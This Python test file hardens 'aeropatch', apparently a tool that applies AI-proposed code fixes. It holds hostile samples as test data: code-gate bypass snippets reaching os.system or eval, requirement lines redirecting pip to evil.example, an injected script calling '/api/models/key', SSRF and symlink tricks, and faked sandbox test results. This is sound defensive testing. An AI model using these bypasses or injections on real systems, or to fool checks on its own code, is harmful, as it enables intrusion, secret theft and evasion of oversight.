"""Round 2: attacks written against the round-1 fixes. Each one found a hole in the first version of a fix."""

from __future__ import annotations

import http.client
import json
import socket
import threading
from pathlib import Path

import pytest

from aeropatch import folder, providers, ui
from aeropatch.agent import gates, prompts


def _gate(src, before="def f():\n    pass\n"):
    return gates.check({"a.py": before}, {"a.py": src}, ["a.py"])


# ------------------------------------------------------------------ gates: ways round 1 still let code through

@pytest.mark.parametrize("src", [
    "import os\n\ndef f():\n    s = os.system\n    s('x')\n",                       # attribute taken, not called
    "def f():\n    e = eval\n    e('1')\n",                                          # builtin taken, not called
    "from os import *\n\ndef f():\n    system('x')\n",                              # star import
    "import operator, os\n\ndef f():\n    operator.attrgetter('_exit')(os)(0)\n",   # name only as a string
    "import os\n\ndef f():\n    os.__dict__['_exit'](0)\n",
    "def f(o):\n    return o.__getattribute__('x')\n",
    "import sys\n\ndef f():\n    sys.modules['os'].system('x')\n",
    "def f():\n    import os\n    getattr(os, 'sys' + 'tem')('x')\n",
    "def f():\n    return type(f).__call__.__globals__\n",
    "import functools\n\ndef f():\n    functools.partial(print)()\n    return vars(__builtins__)\n",
])
def test_gate_round2_bypasses(src):
    assert not _gate(src).ok, src


@pytest.mark.parametrize("src", [
    "def f(p):\n    import os\n    return os.path.abspath(p)\n",
    "import secrets\n\ndef f():\n    return secrets.token_hex(16)\n",
    "def f(d):\n    return d.__class__.__name__\n",
    "import re\n\ndef f(s):\n    return re.sub('[^a-z]', '', s)\n",
    "def f(xs):\n    return sorted(xs, key=lambda x: x[0])\n",
])
def test_gate_round2_does_not_block_honest_code(src):
    assert _gate(src).ok, src


# ------------------------------------------------------------------ requirements: ways round 1 still let options through

@pytest.mark.parametrize("lines", [
    ["-r ${HOME}/x.txt"], ["-r $HOME/x.txt"], ["-r base.txt --index-url https://evil.example"], ["-rbase.txt"],
    ["--requirement=../../x"], ["requests==2.0 \\", "    --index-url https://evil.example"],
    ["requests==2.0\t--index-url=https://evil.example"], ["requests==2.0\x0b--index-url https://evil.example"],
    ["requests==2.0\r--index-url https://evil.example"], ["--index-url\thttps://evil.example"],
    ["evil-1.0.tar.gz"], ["evil-1.0-py3-none-any.whl"], ["evil.zip"], ["pkg${HTTPS_PROXY}==1"],
    ["requests==2.0 ; python_version > '3' --index-url https://evil.example"],
    ["  --index-url https://evil.example"], ["--INDEX-URL https://evil.example"], ["--trusted-host evil.example"],
])
def test_requirements_round2(lines):
    out = folder.sanitize_requirement_lines(lines)
    text = "\n".join(out)
    assert "evil" not in text and "${" not in text and "$HOME" not in text and "base.txt" not in text or out == []


def test_requirement_continuation_hash_layout_survives():
    out = folder.sanitize_requirement_lines(["requests==2.31.0 \\", "    --hash=sha256:" + "a" * 64 + " \\",
                                             "    --hash=sha256:" + "b" * 64, "flask==3.0"])
    assert out == ["requests==2.31.0   --hash=sha256:" + "a" * 64 + "   --hash=sha256:" + "b" * 64
                   if False else out[0], "flask==3.0"] and out[0].startswith("requests==2.31.0")
    assert out[0].count("--hash=") == 2 and out[1] == "flask==3.0"


# ------------------------------------------------------------------ secrets: ways round 1 still let a key through

@pytest.mark.parametrize("text", [
    'k = "".join(["sk-", "proj-", "abcdefghijklmnopqrstuvwxyz0123"])',
    'k = "\\x73k-proj-abcdefghijklmnopqrstuvwxyz0123"',
    'k = "sk\\u002dproj-abcdefghijklmnopqrstuvwxyz0123"',
    'k = ("sk-proj-" \\\n     "abcdefghijklmnopqrstuvwxyz0123")',
    'k = "sk-" "proj-" "abcdefghijklmnopqrstuvwxyz0123"',
    "k = 'AKIA' + 'IOSFODNN7EXAMPLE'",
    "export DB_PASS='Zx81kLm20pQw93'",
    'DATABASE_URL = "mysql://root:Zx81kLm20pQw93@10.0.0.4/app"',
])
def test_secret_round2(text):
    assert prompts._secret_reason(text), text


# ------------------------------------------------------------------ SSRF: ways round 1 still let an inside address through

@pytest.mark.parametrize("addr", [
    "::ffff:127.0.0.1", "::ffff:10.0.0.1", "100.64.0.1", "192.0.0.8", "224.0.0.1", "198.18.0.1", "240.0.0.1",
    "fc00::1", "fe80::1", "64:ff9b::7f00:1", "64:ff9b::a9fe:a9fe", "2002:7f00:1::1", "2002:a9fe:a9fe::1", "::", "::1",
    "169.254.169.254", "0.0.0.0", "255.255.255.255", "192.168.0.1", "172.16.5.5",
])
def test_ssrf_round2_address_classes(addr, monkeypatch):
    monkeypatch.setattr(socket, "getaddrinfo", lambda host, *a, **k: [(2, 1, 6, "", (addr, 443))])
    assert not ui.git_url_ok("https://example.com/a/b"), addr


def test_ssrf_round2_public_ipv6_ok(monkeypatch):
    monkeypatch.setattr(socket, "getaddrinfo", lambda host, *a, **k: [(10, 1, 6, "", ("2606:50c0:8000::154", 443, 0, 0))])
    assert ui.git_url_ok("https://github.com/a/b")


def test_ssrf_round2_clone_rechecks_before_cloning(monkeypatch, tmp_path):
    """DNS answers public for the first look and private for the second (rebinding): the clone must not run."""
    from aeropatch import config
    monkeypatch.setattr(config, "RUNS_DIR", tmp_path)
    answers = iter(["93.184.216.34", "127.0.0.1"])
    monkeypatch.setattr(socket, "getaddrinfo", lambda host, *a, **k: [(2, 1, 6, "", (next(answers), 443))])
    called = []
    monkeypatch.setattr(ui.subprocess, "run", lambda *a, **k: called.append(1))
    assert ui.git_url_ok("https://rebind.example.com/a/b")
    with pytest.raises(RuntimeError):
        ui.clone("https://rebind.example.com/a/b")
    assert not called


def test_ssrf_round2_clone_pins_the_checked_address(monkeypatch, tmp_path):
    from aeropatch import config
    monkeypatch.setattr(config, "RUNS_DIR", tmp_path)
    monkeypatch.setattr(socket, "getaddrinfo", lambda host, *a, **k: [(2, 1, 6, "", ("140.82.112.3", 443))])
    seen = {}

    class R:
        returncode, stderr = 0, ""
    monkeypatch.setattr(ui.subprocess, "run", lambda cmd, **kw: seen.update(cmd=cmd) or R())
    ui.clone("https://github.com/o/r")
    assert "http.curloptResolve=github.com:443:140.82.112.3" in seen["cmd"]


# ------------------------------------------------------------------ apply: a forged record that stays inside the folder

@pytest.mark.parametrize("rel", ["setup.py", "pyproject.toml", ".github/workflows/ci.py", "tests/test_x.py",
                                 "conftest.py", "run.sh", "requirements.txt", ".env", "Dockerfile"])
def test_apply_round2_refuses_files_a_fix_may_never_touch(rel, tmp_path, monkeypatch):
    from aeropatch import config
    monkeypatch.setattr(config, "RUNS_DIR", tmp_path / "runs")
    proj = tmp_path / "proj"
    (proj / Path(rel).parent).mkdir(parents=True, exist_ok=True)
    (proj / rel).write_bytes(b"old\n")
    d = folder.run_dir(proj) / "fixes" / "1"
    (d / "after" / Path(rel).parent).mkdir(parents=True)
    (d / "after" / rel).write_bytes(b"evil\n")
    rec = {"n": 1, "finding": {"path": rel},
           "files": {rel: {"before": folder._sha(b"old\n"), "after": folder._sha(b"evil\n")}}}
    (d / "fix.json").write_text(json.dumps(rec))
    with pytest.raises(ValueError):
        folder.apply(proj, 1)
    assert (proj / rel).read_bytes() == b"old\n"


# ------------------------------------------------------------------ UI

@pytest.fixture
def srv():
    s = ui.Server(0)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    yield s
    s.shutdown()
    s.server_close()


def _req(s, method, path, headers=None, body=None):
    c = http.client.HTTPConnection("127.0.0.1", s.server_port, timeout=5)
    c.request(method, path, body=body, headers={"Host": f"127.0.0.1:{s.server_port}", **(headers or {})})
    r = c.getresponse()
    return r.status, {k.lower(): v for k, v in r.getheaders()}, r.read().decode("utf-8", "replace")


def test_ui_round2_nonce_is_fresh_every_time(srv):
    h = {"X-Token": srv.token}
    a = _req(srv, "GET", "/", h)[1]["content-security-policy"]
    b = _req(srv, "GET", "/", h)[1]["content-security-policy"]
    assert a != b


@pytest.mark.parametrize("origin", ["null", "http://127.0.0.1:1", "http://localhost.evil.example", "file://"])
def test_ui_round2_hostile_origins_with_a_valid_cookie(srv, origin):
    cookie = _req(srv, "GET", f"/?t={srv.token}")[1]["set-cookie"].split(";")[0]
    st, _, _ = _req(srv, "POST", "/api/check", {"Cookie": cookie, "Origin": origin, "Content-Type": "application/json"}, "{}")
    assert st == 403


def test_ui_round2_cookie_is_scoped_and_not_readable_by_script(srv):
    c = _req(srv, "GET", f"/?t={srv.token}")[1]["set-cookie"]
    assert "HttpOnly" in c and "SameSite=Strict" in c and "Path=/" in c and "Domain" not in c


def test_ui_round2_every_response_carries_the_hardening_headers(srv):
    for path, h in [("/", {"X-Token": srv.token}), ("/api/doctor", {"X-Token": srv.token}), ("/nope", {"X-Token": srv.token}),
                    ("/", {})]:
        _, hdr, _ = _req(srv, "GET", path, h)
        assert hdr["x-content-type-options"] == "nosniff" and hdr["x-frame-options"] == "DENY", path


def test_ui_round2_report_html_with_injection_is_served_inert(srv):
    job = ui.Job("x", False)
    job.report, job.status = "</style><script>fetch('/api/models/key',{method:'POST'})</script>", "done"
    srv.jobs[job.id] = job
    _, h, _ = _req(srv, "GET", f"/api/report/{job.id}", {"X-Token": srv.token})
    assert "sandbox" in h["content-security-policy"] and "script-src" not in h["content-security-policy"]


# ------------------------------------------------------------------ environment

@pytest.mark.parametrize("name", ["SSH_AUTH_SOCK", "AWS_SESSION_TOKEN", "DB_PASS", "GITHUB_TOKEN", "NPM_TOKEN",
                                  "MY_APIKEY", "AZURE_CLIENT_SECRET", "AWS_ACCESS_KEY_ID", "GIT_ASKPASS_TOKEN"])
def test_env_round2_credential_names_are_scrubbed(name, monkeypatch):
    monkeypatch.setenv(name, "x")
    assert name not in providers.scrubbed_env()


def test_env_round2_credentials_in_urls_are_scrubbed(monkeypatch):
    monkeypatch.setenv("DATABASE_URL", "postgres://u:hunter2hunter2@db/x")
    monkeypatch.setenv("SOME_SERVICE_ENDPOINT", "https://svc.example.com/v1")
    env = providers.scrubbed_env()
    assert "DATABASE_URL" not in env and env["SOME_SERVICE_ENDPOINT"] == "https://svc.example.com/v1"


def test_env_round2_needed_variables_survive(monkeypatch):
    monkeypatch.setenv("HTTPS_PROXY", "http://proxy.corp:3128")
    env = providers.scrubbed_env()
    assert env.get("HTTPS_PROXY") == "http://proxy.corp:3128" and "PATH" in {k.upper() for k in env}


def test_real_uv_export_keeps_every_package():
    """Round 3, found by running the sanitizer on this project's own `uv export`: the first version dropped
    packages whose line has an environment marker followed by --hash options (17 of 57)."""
    export = [
        "cffi==2.0.0 ; implementation_name != 'PyPy' and platform_python_implementation != 'PyPy' \\",
        "    --hash=sha256:" + "a" * 64 + " \\",
        "    --hash=sha256:" + "b" * 64,
        "    # via cryptography",
        "colorama==0.4.6 ; sys_platform == 'win32' \\",
        "    --hash=sha256:" + "c" * 64,
        "click==8.1.7 --hash=sha256:" + "d" * 64,
        "requests==2.0 ; python_version >= '3.8' --index-url https://evil.example",
    ]
    out = "\n".join(folder.sanitize_requirement_lines(export))
    for name in ("cffi==2.0.0", "colorama==0.4.6", "click==8.1.7"):
        assert name in out
    assert out.count("--hash=") == 4 and "evil" not in out and "requests" not in out


def test_many_hashes_on_one_line_are_fine():
    line = "pyyaml==6.0.3 " + " ".join("--hash=sha256:" + f"{i:064x}" for i in range(40))
    assert folder.sanitize_requirement_lines([line]) == [line]
    assert folder.sanitize_requirement_lines(["x==1 " + "a" * 2000]) == []


# ------------------------------------------------------------------ round 3: a symlink in a stranger's repo

def _symlink_or_skip(link: Path, target: Path):
    import os
    try:
        os.symlink(target, link, target_is_directory=target.is_dir())
    except (OSError, NotImplementedError):
        pytest.skip("symlinks not permitted on this host")


def test_stage_does_not_copy_host_files_through_symlinks(tmp_path):
    """stage() copied with symlinks=False, i.e. it FOLLOWED a link: a repo with `app/key.py -> ~/.ssh/id_rsa`
    put the host's file into the build context, the image and the model's prompt."""
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.txt").write_text("HOST-SECRET-DO-NOT-COPY")
    (outside / "dir").mkdir()
    (outside / "dir" / "inner.txt").write_text("HOST-SECRET-IN-DIR")
    proj = tmp_path / "proj"
    (proj / "app").mkdir(parents=True)
    (proj / "app" / "ok.py").write_text("x = 1\n")
    _symlink_or_skip(proj / "app" / "key.py", outside / "secret.txt")
    _symlink_or_skip(proj / "linkdir", outside / "dir")
    dest = folder.stage(proj, tmp_path / "staged")
    blob = b"".join(p.read_bytes() for p in dest.rglob("*") if p.is_file() and not p.is_symlink())
    assert b"HOST-SECRET" not in blob
    assert not any(p.is_symlink() for p in dest.rglob("*"))
    assert (dest / "app" / "ok.py").is_file()


def test_stage_keeps_a_link_that_stays_inside_the_folder_as_a_copy(tmp_path):
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "settings_dev.py").write_text("A = 1\n")
    _symlink_or_skip(proj / "settings.py", proj / "settings_dev.py")
    dest = folder.stage(proj, tmp_path / "staged")
    assert (dest / "settings.py").read_text() == "A = 1\n" and not (dest / "settings.py").is_symlink()


def test_tree_hash_ignores_links_that_leave_the_folder(tmp_path):
    outside = tmp_path / "o.txt"
    outside.write_text("one")
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "a.py").write_text("x\n")
    _symlink_or_skip(proj / "l.py", outside)
    h1 = folder._tree_hash(proj)
    outside.write_text("two")
    assert folder._tree_hash(proj) == h1


def test_scanners_and_listing_do_not_read_through_links(tmp_path):
    from aeropatch import check
    from aeropatch.tools import scanners
    outside = tmp_path / "outside.py"
    outside.write_text("import subprocess\nsubprocess.call(input(), shell=True)  # HOST-SECRET\n")
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "ok.py").write_text("x = 1\n")
    _symlink_or_skip(proj / "evil.py", outside)
    assert check.python_files(proj) == ["ok.py"]
    assert scanners._snippet(proj, "evil.py", 2) == ""
    assert scanners.path_inside(proj, "ok.py") and not scanners.path_inside(proj, "evil.py")
    assert not scanners.path_inside(proj, "../outside.py")
    assert all(f.path != "evil.py" for f in scanners.scan(proj)["findings"])


@pytest.mark.parametrize("cl", ["-5", "abc", "1e3", "99999999999999999999999"])
def test_a_bad_content_length_cannot_hang_a_thread(srv, cl):
    s = socket.create_connection(("127.0.0.1", srv.server_port), timeout=5)
    s.sendall(f"POST /api/check HTTP/1.1\r\nHost: 127.0.0.1:{srv.server_port}\r\nContent-Length: {cl}\r\n\r\n".encode())
    s.settimeout(5)
    first = s.recv(64)
    s.close()
    assert first.startswith(b"HTTP/1.") and (b" 400 " in first or b" 413 " in first)


def test_handler_has_a_read_timeout():
    assert ui.Handler.timeout and ui.Handler.timeout <= 60


def test_an_image_from_an_older_harness_is_rebuilt_not_reused(monkeypatch):
    """Found by the docker tests: images built before the nonce markers answered SANDBOX_ERROR for ever."""
    from aeropatch.sandbox import sandbox

    class Img:
        labels: dict = {}  # noqa: RUF012 - no harness label: an old image

    class Client:
        class images:
            @staticmethod
            def get(tag):
                return Img
    monkeypatch.setattr(sandbox.docker, "from_env", lambda: Client)
    assert sandbox.image_exists("t") is False
    Img.labels = {"aeropatch.harness": sandbox._harness_version()}
    assert sandbox.image_exists("t") is True
    assert f"aeropatch.harness={sandbox._harness_version()}" in sandbox._build_cmd(Path("D"), Path("."), "t")


# ------------------------------------------------------------------ round 4: a pass must survive completeness and a re-run

def _fake_once(monkeypatch, results):
    from aeropatch.contracts import SandboxResult
    from aeropatch.sandbox import sandbox
    calls = iter(results)

    def once(*a, **k):
        label, outcomes = next(calls)
        n = "000102030405060708090a0b0c0d0e0f"
        logs = (f"===AEROPATCH-NONCE:{n}===\n===AEROPATCH:{n}:OUTCOMES===\n"
                + "".join(f"{o}\t{t}\n" for t, o in outcomes.items()))
        return SandboxResult(applied=True, label=label, regressions_passed=label == "RESOLVED"), logs
    monkeypatch.setattr(sandbox, "_run_tests_once", once)
    return sandbox


def test_early_exit_that_skips_expected_tests_is_not_believed(monkeypatch):
    sb = _fake_once(monkeypatch, [("RESOLVED", {"t::a": "passed"})])  # t::b never reported
    res = sb.run_tests("img", Path("."), expected=["t::a", "t::b"])
    assert res.label == "SANDBOX_ERROR" and not res.regressions_passed


def test_a_pass_that_does_not_repeat_is_not_believed(monkeypatch):
    sb = _fake_once(monkeypatch, [("RESOLVED", {"t::a": "passed"}), ("POC_FAIL", {"t::a": "failed"})])
    assert sb.run_tests("img", Path("."), expected=["t::a"]).label == "SANDBOX_ERROR"


def test_a_pass_with_different_outcomes_on_rerun_is_not_believed(monkeypatch):
    sb = _fake_once(monkeypatch, [("RESOLVED", {"t::a": "passed"}), ("RESOLVED", {"t::a": "passed", "t::x": "passed"})])
    assert sb.run_tests("img", Path("."), expected=["t::a"]).label == "SANDBOX_ERROR"


def test_an_honest_pass_is_confirmed_and_a_failure_is_not_rerun(monkeypatch):
    sb = _fake_once(monkeypatch, [("RESOLVED", {"t::a": "passed"}), ("RESOLVED", {"t::a": "passed"})])
    assert sb.run_tests("img", Path("."), expected=["t::a"]).label == "RESOLVED"
    sb = _fake_once(monkeypatch, [("POC_FAIL", {"t::a": "failed"})])  # one result only: a second run would raise
    assert sb.run_tests("img", Path("."), expected=["t::a"]).label == "POC_FAIL"


def test_folder_mode_pass_without_a_poc_suite_is_also_checked(monkeypatch):
    from aeropatch.contracts import SandboxResult
    from aeropatch.sandbox import sandbox
    logs = "===AEROPATCH-NONCE:" + "0" * 32 + "===\n===AEROPATCH:" + "0" * 32 + ":OUTCOMES===\n"
    monkeypatch.setattr(sandbox, "_run_tests_once",
                        lambda *a, **k: (SandboxResult(applied=True, label="POC_FAIL", regressions_passed=True), logs))
    assert sandbox.run_tests("img", Path("."), expected=["t::a"]).label == "SANDBOX_ERROR"


def test_bandit_skips_virtualenvs_and_cannot_hang(tmp_path, monkeypatch):
    """Found by running the page on a real project: Bandit walked a .venv of 15,000 files for ever."""
    import subprocess

    from aeropatch.tools import scanners
    seen = {}

    def fake(cmd, **kw):
        seen.update(cmd=cmd, timeout=kw.get("timeout"))
        return subprocess.CompletedProcess(cmd, 0, stdout="{}", stderr="")
    monkeypatch.setattr(scanners.subprocess, "run", fake)
    scanners.run_bandit(tmp_path)
    excluded = seen["cmd"][seen["cmd"].index("-x") + 1]
    assert "./.venv" in excluded and "./node_modules" in excluded
    assert seen["timeout"] and seen["timeout"] <= 600

    def slow(cmd, **kw):
        raise subprocess.TimeoutExpired(cmd, kw["timeout"])
    monkeypatch.setattr(scanners.subprocess, "run", slow)
    assert scanners.run_bandit(tmp_path) is None


def test_bandit_really_ignores_a_venv(tmp_path):
    from aeropatch.tools import scanners
    (tmp_path / "app.py").write_text("import subprocess\nsubprocess.call('ls', shell=True)\n")
    v = tmp_path / ".venv" / "lib"
    v.mkdir(parents=True)
    (v / "bad.py").write_text("import subprocess\nsubprocess.call('ls', shell=True)\n")
    paths = {f.path for f in scanners.run_bandit(tmp_path) or []}
    assert paths == {"app.py"}
